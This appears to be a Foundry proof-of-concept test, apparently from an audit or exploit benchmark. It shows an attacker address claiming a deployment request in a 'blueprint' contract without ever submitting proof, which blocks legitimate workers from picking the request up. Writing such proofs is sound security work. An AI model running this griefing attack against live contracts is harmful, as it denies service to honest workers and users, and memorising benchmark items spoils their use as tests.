// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_509_L00_r1 is ExhibitHarness {
    address constant WORKER2 = address(0xB0B2);
    address constant WORKER3 = address(0xB0B3);
    address constant ATTACKER = address(0xBAD);

    bytes32 private _unused;

    bytes32 project1;
    bytes32 project2;
    bytes32 req1;
    bytes32 req2;

    function _setupProjects() private {
        project1 = keccak256("project-one");
        project2 = keccak256("project-two");
        req1 = blueprint.createProjectIDAndDeploymentRequest(project1, "proposal-one", "https://example.com");
        req2 = blueprint.createProjectIDAndDeploymentRequest(project2, "proposal-two", "https://example.com");
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);
        _attacker(ATTACKER);

        _setupProjects();

        // BEFORE: a legitimate worker picks up a fresh deployment request.
        vm.prank(WORKER2);
        bool okBefore = _probe(
            "workerPickup",
            address(blueprint),
            abi.encodeWithSelector(blueprint.submitDeploymentRequest.selector, project1, req1)
        );
        assertTrue(okBefore, "before probe should succeed");

        // ATTACK: malicious worker grabs the request and never submits proof.
        vm.prank(ATTACKER);
        blueprint.submitDeploymentRequest(project2, req2);

        // AFTER: a fresh legitimate worker can no longer pick up the request.
        vm.prank(WORKER3);
        bool okAfter = _probe(
            "workerPickup",
            address(blueprint),
            abi.encodeWithSelector(blueprint.submitDeploymentRequest.selector, project2, req2)
        );
        assertFalse(okAfter, "after probe should revert");
    }
}
